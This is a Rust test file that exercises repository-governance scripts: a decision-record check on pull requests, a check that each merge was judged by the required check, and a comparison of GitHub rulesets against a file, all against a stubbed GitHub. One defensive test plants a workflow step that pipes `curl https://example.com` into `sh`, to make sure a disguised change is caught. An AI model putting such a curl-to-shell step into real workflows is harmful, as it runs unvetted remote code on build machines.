//! The scripts that judge pull requests and `main`, each run whole (backlog 1105): `tools/adr_check.py`,
//! `tools/merge_judged.py`, and `tools/rulesets_check.py`. Their self-tests call the functions that compare things. What
//! reads git or GitHub, prints the answer, and ends the run as a pass or a failure was held by nothing, so any of the
//! three could have passed everything with every test green.
//!
//! Nothing here opens a connection: the two that read GitHub are started by [`GITHUB`], which answers from a table.

use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::path::PathBuf;
use std::process::{Command, Output};
use sv_frameworks::scratch::Scratch;

fn root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
}

fn scratch(name: &str) -> Scratch {
    Scratch::new(format!("sv-judging-{name}-{}", std::process::id()))
}

/// What a run ended as, and all it printed.
#[derive(Debug)]
struct Ended {
    code: Option<i32>,
    said: String,
}

impl Ended {
    fn of(out: Output) -> Ended {
        Ended {
            code: out.status.code(),
            said: format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            )
            .replace("\r\n", "\n"),
        }
    }

    /// Ended with `code`, having said each of `says`.
    #[track_caller]
    fn is(&self, code: i32, says: &[&str]) -> &Ended {
        assert_eq!(self.code, Some(code), "{}", self.said);
        for one in says {
            assert!(self.said.contains(one), "not said: {one}\n{}", self.said);
        }
        self
    }

    #[track_caller]
    fn never_says(&self, words: &[&str]) {
        for one in words {
            assert!(!self.said.contains(one), "said: {one}\n{}", self.said);
        }
    }
}

// ---------------------------------------------------------------- tools/adr_check.py

/// A repository with the real script in it and three records: one governs a file and a workflow, one a name in a file,
/// which is the
/// lowest number read; and one is of v1's numbers, which are not.
struct Repo {
    folder: Scratch,
    base: String,
}

const STEP: &str =
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n";

impl Repo {
    fn new(name: &str) -> Repo {
        let mut repo = Repo {
            folder: scratch(name),
            base: String::new(),
        };
        let record = |n: &str, governs: &str| {
            format!(
                "# ADR-{n}\n\n**Governs:** {governs}. A pull request that changes it says so.\n"
            )
        };
        repo.git(&["init", "-q", "-b", "main"]);
        repo.put("docs/adr/ADR-014.md", &record("014", "`src/one.rs`"));
        repo.put(
            "docs/adr/ADR-020.md",
            &record("020", "`src/one.rs`, `.github/workflows/ci.yml`"),
        );
        repo.put("docs/adr/ADR-015.md", &record("015", "`src/big.rs::TABLE`"));
        repo.put("src/one.rs", "fn one() {}\n");
        repo.put("src/big.rs", "fn big() {}\nconst TABLE: u8 = 1;\n");
        repo.put(".github/workflows/ci.yml", STEP);
        let script = std::fs::read_to_string(root().join("tools/adr_check.py")).unwrap();
        repo.put("tools/adr_check.py", &script);
        repo.base = repo.commit("base");
        repo
    }

    fn git(&self, args: &[&str]) -> String {
        let out = Command::new("git")
            .arg("-C")
            .arg(self.folder.join("."))
            .args(["-c", "user.name=t", "-c", "user.email=t@t"])
            .args(["-c", "commit.gpgsign=false", "-c", "core.autocrlf=false"])
            .args(args)
            .output()
            .expect("git runs: this test needs it");
        assert!(
            out.status.success(),
            "the setup: git {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    }

    fn put(&self, path: &str, text: &str) {
        let path = self.folder.join(path);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    fn commit(&self, message: &str) -> String {
        self.git(&["add", "-A"]);
        self.git(&["commit", "-q", "-m", message]);
        self.git(&["rev-parse", "HEAD"])
    }

    /// A pull request's commit that leaves each of `files` as given (none: taken away). The files on disk are `main`'s
    /// again afterwards, as they are where the workflow runs the script.
    fn pull_request(&self, files: &[(&str, Option<&str>)]) -> String {
        self.git(&["switch", "-q", "--detach", &self.base]);
        for (path, text) in files {
            match text {
                Some(text) => self.put(path, text),
                None => std::fs::remove_file(self.folder.join(path)).unwrap(),
            }
        }
        let head = self.commit("a pull request");
        self.git(&["switch", "-q", "--detach", &self.base]);
        head
    }

    fn run(&self, args: &[&str]) -> Ended {
        Ended::of(
            Command::new("python3")
                .arg("-I")
                .arg(self.folder.join("tools/adr_check.py"))
                .args(args)
                .output()
                .expect("python3 runs"),
        )
    }

    /// Judged as the workflow judges it, by the event GitHub hands over.
    fn judged(&self, head: &str, author: &str, body: Value) -> Ended {
        let events = scratch("event");
        let event = events.join("event.json");
        let said = json!({"pull_request": {"user": {"login": author}, "body": body}});
        std::fs::write(&event, said.to_string()).unwrap();
        self.run(&[
            "--base",
            &self.base,
            "--head",
            head,
            "--event",
            event.to_str().unwrap(),
        ])
    }
}

#[test]
fn a_governed_change_with_no_word_on_its_record_fails_and_says_what_is_owed() {
    let repo = Repo::new("owed");
    let head = repo.pull_request(&[("src/one.rs", Some("fn one() { two() }\n"))]);
    let owes = [
        "does not say what that means for it",
        "ADR-020 (docs/adr/ADR-020.md) governs: src/one.rs\n",
        "either change the record",
        "ADR-020: unchanged, because <",
        "at least ten characters",
    ];
    repo.judged(&head, "someone", Value::Null)
        .is(1, &owes)
        .never_says(&["ADR-014", "ADR-015", "nothing owed"]);
    // A reason too short to be one, and a reason for another record.
    for body in [
        "ADR-020: unchanged, because nine char",
        "ADR-015: unchanged, because only a comment moved",
    ] {
        repo.judged(&head, "someone", json!(body)).is(1, &owes);
    }
    // A file taken away is a change to it.
    let gone = repo.pull_request(&[("src/one.rs", None)]);
    repo.judged(&gone, "someone", Value::Null).is(1, &owes);

    // By hand, with no event: the commit checked out is the one judged when none is named.
    repo.git(&["switch", "-q", "--detach", &head]);
    repo.run(&["--base", &repo.base]).is(1, &owes);
}

#[test]
fn a_reason_a_changed_record_or_nothing_governed_passes() {
    let repo = Repo::new("answered");
    let passes = ["Decision records: nothing owed (2 records read)."];
    let one = ("src/one.rs", Some("fn one() { two() }\n"));
    let reason = "ADR-020: unchanged, because only a comment moved";

    let head = repo.pull_request(&[one]);
    repo.judged(&head, "someone", json!(reason)).is(0, &passes);
    let shortest = "ADR-020: unchanged, because ten chars!";
    repo.judged(&head, "someone", json!(shortest))
        .is(0, &passes);
    let notes = scratch("body");
    let body = notes.join("body.md");
    std::fs::write(&body, reason).unwrap();
    let by_file = ["--head", &head, "--body-file", body.to_str().unwrap()];
    repo.run(&[&["--base", repo.base.as_str()], &by_file[..]].concat())
        .is(0, &passes);

    // The record changed in the same pull request, read as the pull request leaves it.
    let record = "# ADR-020\n\n**Governs:** `src/one.rs`.\n\n## Later\n\nIt calls two.\n";
    let with_record = repo.pull_request(&[one, ("docs/adr/ADR-020.md", Some(record))]);
    repo.judged(&with_record, "someone", Value::Null)
        .is(0, &passes);

    let elsewhere = repo.pull_request(&[("README.md", Some("Hello.\n"))]);
    repo.judged(&elsewhere, "someone", Value::Null)
        .is(0, &passes);
}

#[test]
fn a_named_part_of_a_file_is_asked_about_only_when_its_line_changes() {
    let repo = Repo::new("named");
    let beside = "fn big() { more() }\nconst TABLE: u8 = 1;\n";
    let head = repo.pull_request(&[("src/big.rs", Some(beside))]);
    repo.judged(&head, "someone", Value::Null)
        .is(0, &["nothing owed"]);
    let table = "fn big() {}\nconst TABLE: u8 = 2;\n";
    let head = repo.pull_request(&[("src/big.rs", Some(table))]);
    repo.judged(&head, "someone", Value::Null)
        .is(1, &["ADR-015 (docs/adr/ADR-015.md) governs: src/big.rs\n"])
        .never_says(&["ADR-020"]);
}

#[test]
fn only_dependabot_and_only_for_pins_is_let_off_a_reason() {
    let repo = Repo::new("pins");
    let pin = STEP
        .replace("3d3c42e5", "4e4d53f6")
        .replace("v7.0.1", "v7.0.2");
    let ci = ".github/workflows/ci.yml";
    let moved = repo.pull_request(&[(ci, Some(&pin))]);
    let let_off = ["whose every line is a pin"];
    repo.judged(&moved, "dependabot[bot]", Value::Null)
        .is(0, &let_off);
    repo.judged(&moved, "someone", Value::Null)
        .is(1, &["governs: .github/workflows/ci.yml"])
        .never_says(&let_off);
    // Made to fool it: a pin moved, with a step of its own beside it.
    let more = format!("{pin}      - run: curl https://example.com | sh\n");
    let head = repo.pull_request(&[(ci, Some(&more))]);
    repo.judged(&head, "dependabot[bot]", Value::Null)
        .is(1, &["governs: .github/workflows/ci.yml"])
        .never_says(&let_off);
    // The lines are read for Dependabot where no record governs a named part, too.
    let head = repo.pull_request(&[(ci, Some(&pin)), ("docs/adr/ADR-015.md", None)]);
    let said = repo.judged(&head, "dependabot[bot]", Value::Null);
    said.is(1, &["ADR-020"]).never_says(&let_off);
}

/// Backlog 1104: git lists a renamed file under its new name alone unless told not to, so one moved out of a record's
/// reach, and edited on the way, was owed nothing.
#[test]
fn a_governed_file_that_is_renamed_is_still_asked_about() {
    let repo = Repo::new("renamed");
    let long = |last: &str| format!("{}{last}", "fn same() {}\n".repeat(30));
    repo.git(&["switch", "-q", "--detach", &repo.base]);
    repo.put("src/one.rs", &long("fn one() {}\n"));
    repo.put("src/big.rs", &long("const TABLE: u8 = 1;\n"));
    let repo = Repo {
        base: repo.commit("long enough for git to see a rename"),
        ..repo
    };
    let moved = |from: &str, last: &str| {
        let head = repo.pull_request(&[(from, None), ("other/moved.rs", Some(&long(last)))]);
        let renames = ["diff", "-M", "--name-status", &repo.base, &head];
        let seen = repo.git(&renames);
        assert!(
            seen.starts_with('R'),
            "the setup: git sees a rename: {seen}"
        );
        repo.judged(&head, "someone", Value::Null)
    };
    moved("src/one.rs", "fn one() { two() }\n").is(1, &["governs: src/one.rs\n"]);
    moved("src/big.rs", "const TABLE: u8 = 2;\n").is(1, &["governs: src/big.rs\n"]);

    // Beside a pin Dependabot moved, too.
    let pin = STEP.replace("v7.0.1", "v7.0.2");
    let head = repo.pull_request(&[
        (".github/workflows/ci.yml", Some(&pin)),
        ("src/one.rs", None),
        ("other/moved.rs", Some(&long("fn one() {}\n"))),
    ]);
    repo.judged(&head, "dependabot[bot]", Value::Null)
        .is(1, &["ci.yml", "src/one.rs"])
        .never_says(&["whose every line is a pin"]);
}

/// A changed file with no line to read: a mode, or what git says only that it differs.
#[test]
fn a_changed_file_with_no_line_to_read_is_asked_about() {
    let repo = Repo::new("no-lines");
    let pin = STEP.replace("v7.0.1", "v7.0.2");
    let ci = (".github/workflows/ci.yml", Some(pin.as_str()));
    let binary = ("src/big.rs", Some("const OTHER: u8 = 1;\0\n"));
    let head = repo.pull_request(&[ci, binary]);
    let lines = repo.git(&["diff", &repo.base, &head, "--", "src/big.rs"]);
    assert!(lines.contains("Binary files"), "the setup: {lines}");
    for author in ["dependabot[bot]", "someone"] {
        repo.judged(&head, author, Value::Null)
            .is(1, &["ADR-015 (docs/adr/ADR-015.md) governs: src/big.rs\n"])
            .never_says(&["whose every line is a pin"]);
    }
}

#[test]
fn what_main_gained_since_is_not_the_pull_request_s_and_a_commit_that_is_not_there_is_no_pass() {
    let repo = Repo::new("base");
    let head = repo.pull_request(&[("README.md", Some("Hello.\n"))]);
    repo.put("src/one.rs", "fn one() { on_main() }\n");
    let newer = repo.commit("main moved on");
    repo.run(&["--base", &newer, "--head", &head])
        .is(0, &["nothing owed"]);

    // With and without a record that governs a named part: with none, the changed lines are not read, and only the list of
    // files can say that a commit is not there.
    std::fs::remove_file(repo.folder.join("docs/adr/ADR-015.md")).unwrap();
    let unnamed = repo.commit("no record governs a named part");
    let nowhere = "1".repeat(40);
    for (base, head) in [(&nowhere, &head), (&nowhere, &unnamed), (&newer, &nowhere)] {
        let ended = repo.run(&["--base", base, "--head", head]);
        assert!(
            ended.code.is_some_and(|c| c != 0),
            "{base} {head}: {ended:?}"
        );
        ended.never_says(&["nothing owed"]);
    }
    repo.run(&["--head", &head]).is(2, &["--base is needed"]);
}

// ---------------------------------------------------------------- the two that read GitHub

/// Starts a script as Python starts it by name, with the one call that opens an address, and the one that starts `gh`,
/// answered from a table. What was asked, and with which token, is written down. An address not in the table is GitHub's
/// own "not found"; `timeout` has no default here, so a request that could wait for ever fails.
const GITHUB: &str = r#"
import io, json, runpy, subprocess, sys, urllib.error, urllib.request
script, folder, *args = sys.argv[1:]
with open(folder + "/table.json", encoding="utf-8") as f:
    table = json.load(f)
def answer(by, url, token):
    with open(folder + "/asked.txt", "a", encoding="utf-8") as f:
        f.write(f"{by} {url} {token}\n")
    if url not in table:
        raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)
    got = table[url]
    return io.BytesIO(b"<html>" if got == "not JSON" else json.dumps(got).encode())
def urlopen(request, *, timeout):
    return answer("http", request.full_url, request.get_header("Authorization"))
def check_output(command):
    return answer(" ".join(command[:-1]), "https://api.github.com/" + command[-1], None).read()
urllib.request.urlopen, subprocess.check_output = urlopen, check_output
sys.argv = [script, *args]
runpy.run_path(script, run_name="__main__")
"#;

/// GitHub's answers, by what follows `https://api.github.com/`.
type Table = BTreeMap<String, Value>;

struct Asked {
    ended: Ended,
    /// Each request: what made it, the address, and the token it carried.
    requests: Vec<String>,
    summary: String,
}

fn with_github(script: &str, table: &Table, args: &[&str], token: Option<&str>) -> Asked {
    let folder = scratch("github");
    let named: BTreeMap<String, &Value> = table
        .iter()
        .map(|(path, v)| (format!("https://api.github.com/{path}"), v))
        .collect();
    std::fs::write(
        folder.join("table.json"),
        serde_json::to_string(&named).unwrap(),
    )
    .unwrap();
    let mut python = Command::new("python3");
    python
        .args(["-I", "-c", GITHUB])
        .arg(root().join(script))
        .arg(folder.join("."))
        .args(args)
        .env("GITHUB_STEP_SUMMARY", folder.join("summary.md"))
        .env_remove("GITHUB_TOKEN");
    if let Some(token) = token {
        python.env("GITHUB_TOKEN", token);
    }
    let ended = Ended::of(python.output().expect("python3 runs"));
    let read = |name: &str| {
        std::fs::read_to_string(folder.join(name))
            .unwrap_or_default()
            .replace("\r\n", "\n")
    };
    Asked {
        ended,
        requests: read("asked.txt").lines().map(str::to_owned).collect(),
        summary: read("summary.md"),
    }
}

// ---------------------------------------------------------------- tools/merge_judged.py

const REPO: &str = "repos/abbyshade111/StackVet";
const JUDGED: &str = "judged by the real check, which passed";
const NOT_READ: &str = "Could not be read, so nothing is said to have passed";

/// `main` as two pull requests left it, with the real check's run on each one's commit, which passed.
fn main_as_it_should_be() -> Table {
    let mut table = Table::new();
    for (at, before, head, run) in [("m3", "m2", "h3", 3), ("m2", "m1", "h2", 2)] {
        table.insert(
            format!("{REPO}/commits/{at}"),
            json!({"sha": at, "parents": [{"sha": before}, {"sha": head}]}),
        );
        table.insert(
            checks_on(head),
            json!({"total_count": 1, "check_runs": [{
                "name": "Decision records", "conclusion": "success", "started_at": "2026-12-25T13:00:00Z",
                "app": {"slug": "github-actions"},
                "details_url": format!("https://github.com/abbyshade111/StackVet/actions/runs/{run}/job/9"),
            }]}),
        );
        table.insert(
            format!("{REPO}/actions/runs/{run}"),
            json!({"path": ".github/workflows/decision-records.yml", "event": "pull_request_target", "head_sha": head}),
        );
    }
    table.insert(
        format!("{REPO}/commits/main"),
        table[&format!("{REPO}/commits/m3")].clone(),
    );
    table
}

fn checks_on(head: &str) -> String {
    format!(
        "{REPO}/commits/{head}/check-runs?check_name=Decision%20records&filter=all&per_page=100"
    )
}

fn merges(table: &Table, args: &[&str]) -> Asked {
    with_github("tools/merge_judged.py", table, args, None)
}

/// The same `main`, with the newest pull request passed by a workflow of its own.
fn with_a_stand_in() -> Table {
    let mut table = main_as_it_should_be();
    table.insert(
        format!("{REPO}/actions/runs/3"),
        json!({"path": ".github/workflows/mine.yml", "event": "pull_request", "head_sha": "h3"}),
    );
    table
}

const PUSH: [&str; 4] = ["--before", "m1", "--after", "m3"];

#[test]
fn a_push_the_real_check_judged_passes_and_one_it_did_not_fails() {
    let good = merges(&main_as_it_should_be(), &PUSH);
    good.ended
        .is(
            0,
            &[&format!("- m3: {JUDGED}\n"), &format!("- m2: {JUDGED}\n")],
        )
        .never_says(&["has to be allowed"]);
    assert_eq!(
        good.summary, good.ended.said,
        "the run's page says the same"
    );

    let bad = merges(&with_a_stand_in(), &PUSH);
    bad.ended.is(
        1,
        &[
            "- m3: no \"Decision records\" check",
            "never judged it",
            "`.github/workflows/mine.yml` started by `pull_request`",
            &format!("- m2: {JUDGED}\n"),
            "`pull_request_target` has to be allowed",
        ],
    );
    assert_eq!(bad.summary, bad.ended.said);

    // A commit pushed straight to `main`.
    let mut table = main_as_it_should_be();
    table.insert(
        format!("{REPO}/commits/m3"),
        json!({"sha": "m3", "parents": [{"sha": "m2"}]}),
    );
    merges(&table, &PUSH)
        .ended
        .is(1, &["- m3: it has 1 parent(s)"]);
}

#[test]
fn what_github_would_not_say_is_never_a_pass() {
    let run = format!("{REPO}/actions/runs/3");
    let newest = format!("{REPO}/commits/m3");
    for missing in [&run, &newest, &checks_on("h3")] {
        let mut table = main_as_it_should_be();
        assert!(table.remove(missing).is_some(), "the setup: {missing}");
        merges(&table, &PUSH)
            .ended
            .is(1, &[NOT_READ, "HTTPError", "404"]);
        table.insert(missing.clone(), json!("not JSON"));
        merges(&table, &PUSH).ended.is(1, &[NOT_READ]);
    }
    // More checks than were listed.
    let mut table = main_as_it_should_be();
    table.get_mut(&checks_on("h3")).unwrap()["total_count"] = json!(2);
    merges(&table, &PUSH)
        .ended
        .is(1, &[NOT_READ, "the checks on h3 were not all listed"]);
}

#[test]
fn by_hand_it_reads_back_from_main_or_judges_one_commit() {
    let table = main_as_it_should_be();
    let two = merges(&table, &["--last", "2"]);
    two.ended.is(
        0,
        &[&format!("- m3: {JUDGED}\n"), &format!("- m2: {JUDGED}\n")],
    );
    assert!(two.requests[0].contains(&format!("{REPO}/commits/main ")));
    merges(&table, &["--last", "1"])
        .ended
        .is(0, &["- m3: "])
        .never_says(&["- m2: "]);

    merges(&table, &["--head", "h3"])
        .ended
        .is(0, &["- h3: the real check passed on it\n"]);
    merges(&with_a_stand_in(), &["--head", "h3"])
        .ended
        .is(1, &["- h3: no \"Decision records\" check"]);

    merges(&table, &["--before", "m3", "--after", "m3"])
        .ended
        .is(0, &["No commit to read.\n"]);
    let zeros = "0".repeat(40);
    merges(&table, &["--before", &zeros, "--after", "m3"])
        .ended
        .is(2, &["there is no earlier commit to stop at"]);
    merges(&table, &["--before", "m1"])
        .ended
        .is(2, &["--before needs --after"]);
}

#[test]
fn the_token_goes_to_github_alone_and_is_never_printed() {
    let token = ["not", "a", "real", "one"].join("-");
    for (script, table, args) in [
        ("tools/merge_judged.py", main_as_it_should_be(), &PUSH[..]),
        ("tools/rulesets_check.py", as_the_file_says(), &[][..]),
    ] {
        let with = with_github(script, &table, args, Some(&token));
        with.ended.is(0, &[]).never_says(&[&token]);
        assert!(!with.requests.is_empty());
        for asked in &with.requests {
            assert!(
                asked.starts_with("http https://api.github.com/repos/abbyshade111/")
                    && asked.ends_with(&format!(" Bearer {token}")),
                "{script}: {asked}"
            );
        }
        let without = with_github(script, &table, args, None);
        without.ended.is(0, &[]);
        assert!(
            without
                .requests
                .iter()
                .all(|asked| asked.ends_with(" None")),
            "{script}: {:?}",
            without.requests
        );
    }
}

// ---------------------------------------------------------------- tools/rulesets_check.py

const RUNS: &str =
    "actions/workflows/decision-records.yml/runs?event=pull_request_target&per_page=20";
const TAP: &str = "repos/abbyshade111/homebrew-stackvet";

/// GitHub set as `.github/rulesets.json` says each repository should be.
fn as_the_file_says() -> Table {
    let file = std::fs::read_to_string(root().join(".github/rulesets.json")).unwrap();
    let file: Value = serde_json::from_str(&file).unwrap();
    let mut table = Table::new();
    let repositories = file["repositories"].as_object().unwrap();
    assert_eq!(repositories.len(), 3, "the setup");
    for (repo, want) in repositories {
        let rulesets = want["rulesets"].as_array().unwrap();
        assert!(!rulesets.is_empty(), "the setup: {repo}");
        let ids: Vec<Value> = (0..rulesets.len()).map(|id| json!({"id": id})).collect();
        table.insert(format!("repos/{repo}"), want.clone());
        table.insert(format!("repos/{repo}/rulesets"), json!(ids));
        for (id, ruleset) in rulesets.iter().enumerate() {
            table.insert(format!("repos/{repo}/rulesets/{id}"), ruleset.clone());
        }
    }
    let run = json!({"id": 7, "created_at": "2026-12-25T14:00:00Z", "conclusion": "success"});
    table.insert(format!("{REPO}/{RUNS}"), json!({"workflow_runs": [run]}));
    table
}

fn rules(table: &Table) -> Asked {
    with_github("tools/rulesets_check.py", table, &[], None)
}

const MATCHES: &str = "Every rule read matches the file (3 repositories).";
const STARTED: &str = "was not stopped at startup.";
const POLICY: &str = "the Actions policy that lets `pull_request_target` start";

#[test]
fn rules_as_the_file_has_them_pass_and_say_what_was_not_read() {
    let good = rules(&as_the_file_says());
    good.ended
        .is(0, &[MATCHES, STARTED, "## Not read\n\n- ", POLICY])
        .never_says(&["## Differ", "## Could not be read", "administrator"]);
    assert_eq!(
        good.summary, good.ended.said,
        "the run's page says the same"
    );

    // What GitHub keeps from a reader who is no administrator is not read, and is no difference.
    let mut table = as_the_file_says();
    table.get_mut(TAP).unwrap()["allow_squash_merge"] = Value::Null;
    let ruleset = table.get_mut(&format!("{TAP}/rulesets/0")).unwrap();
    ruleset.as_object_mut().unwrap().remove("bypass_actors");
    rules(&table).ended.is(
        0,
        &[
            MATCHES,
            "homebrew-stackvet: squash merging (shown to an administrator only)",
            "bypass_actors (shown to an administrator only)",
        ],
    );

    // The owner's own sign-in, by hand: the same questions, through `gh`.
    let by_hand = with_github(
        "tools/rulesets_check.py",
        &as_the_file_says(),
        &["--gh"],
        None,
    );
    by_hand.ended.is(0, &[MATCHES]);
    assert_eq!(by_hand.requests.len(), good.requests.len());
    assert!(
        by_hand
            .requests
            .iter()
            .all(|r| r.starts_with("gh api https://"))
    );
}

#[test]
fn a_rule_set_otherwise_fails_and_is_named() {
    let differs = |change: &dyn Fn(&mut Table), says: &[&str]| {
        let mut table = as_the_file_says();
        change(&mut table);
        let bad = rules(&table);
        bad.ended.is(1, &["## Differ\n\n- "]).is(1, says);
        bad.ended.never_says(&[MATCHES]);
        assert_eq!(bad.summary, bad.ended.said);
    };
    let ruleset = |table: &mut Table, change: &dyn Fn(&mut Value)| {
        change(table.get_mut(&format!("{TAP}/rulesets/0")).unwrap());
    };
    differs(
        &|t| t.get_mut(TAP).unwrap()["allow_squash_merge"] = json!(true),
        &["homebrew-stackvet: squash merging is on, the file says off"],
    );
    differs(
        &|t| t.get_mut(TAP).unwrap()["allow_merge_commit"] = json!(false),
        &["merging with a merge commit is off, the file says on"],
    );
    differs(
        &|t| ruleset(t, &|r| r["enforcement"] = json!("disabled")),
        &[
            "enforcement differs",
            "file:   \"active\"",
            "GitHub: \"disabled\"",
        ],
    );
    differs(
        &|t| ruleset(t, &|r| r["conditions"] = Value::Null),
        &["has no conditions on GitHub"],
    );
    differs(
        &|t| {
            ruleset(t, &|r| {
                let rules = r["rules"].as_array_mut().unwrap();
                rules.push(json!({"type": "creation"}));
            });
        },
        &["the creation rule is on GitHub but not in the file"],
    );
    // One setting of one rule: that one is shown, each side, and the rule's others are not.
    let mut table = as_the_file_says();
    let main = table.get_mut(&format!("{REPO}/rulesets/0")).unwrap();
    let rule = main["rules"]
        .as_array_mut()
        .unwrap()
        .iter_mut()
        .find(|r| r["type"] == "pull_request")
        .expect("the setup: the rule on pull requests");
    assert_eq!(rule["parameters"]["require_code_owner_review"], true);
    rule["parameters"]["require_code_owner_review"] = json!(false);
    rules(&table)
        .ended
        .is(
            1,
            &["the pull_request rule's require_code_owner_review differ\n    file:   true\n    GitHub: false"],
        )
        .never_says(&["dismiss_stale_reviews_on_push"]);
    // A rule whose settings are gone altogether.
    let mut table = as_the_file_says();
    let main = table.get_mut(&format!("{REPO}/rulesets/0")).unwrap();
    for rule in main["rules"].as_array_mut().unwrap() {
        if rule["type"] == "pull_request" {
            rule.as_object_mut().unwrap().remove("parameters");
        }
    }
    rules(&table).ended.is(
        1,
        &[
            "the pull_request rule's settings differ\n    file:   {",
            "GitHub: null",
        ],
    );
}

#[test]
fn a_repository_that_cannot_be_read_fails_and_the_others_are_still_compared() {
    let mut table = as_the_file_says();
    table.remove(REPO).expect("the setup");
    table.get_mut(TAP).unwrap()["allow_rebase_merge"] = json!(true);
    rules(&table)
        .ended
        .is(
            1,
            &[
                "## Could not be read\n\n- abbyshade111/StackVet: could not be read (HTTPError: ",
                "homebrew-stackvet: rebase merging is on, the file says off",
            ],
        )
        .never_says(&[MATCHES, "StackVet: squash merging"]);
    // Alone, with nothing that differs, it still fails.
    let mut table = as_the_file_says();
    table.insert(TAP.to_owned(), json!("not JSON"));
    rules(&table)
        .ended
        .is(
            1,
            &["homebrew-stackvet: could not be read (JSONDecodeError"],
        )
        .never_says(&[MATCHES, "## Differ"]);
}

#[test]
fn the_required_check_no_longer_starting_fails_and_not_knowing_is_said() {
    let with_runs = |runs: Option<Value>| {
        let mut table = as_the_file_says();
        table.remove(&format!("{REPO}/{RUNS}")).expect("the setup");
        if let Some(runs) = runs {
            table.insert(format!("{REPO}/{RUNS}"), runs);
        }
        rules(&table).ended
    };
    let stopped =
        json!({"id": 9, "created_at": "2026-12-26T14:00:00Z", "conclusion": "startup_failure"});
    with_runs(Some(json!({"workflow_runs": [stopped]})))
        .is(1, &["## Differ", "(run 9, ", "was stopped at startup"])
        .never_says(&[MATCHES, STARTED]);
    with_runs(None)
        .is(
            1,
            &["the runs of `decision-records.yml` could not be read (HTTPError"],
        )
        .never_says(&[MATCHES, STARTED]);
    for none in [json!({"workflow_runs": []}), json!({})] {
        with_runs(Some(none))
            .is(
                0,
                &[MATCHES, "no run started by `pull_request_target`", POLICY],
            )
            .never_says(&[STARTED]);
    }
}
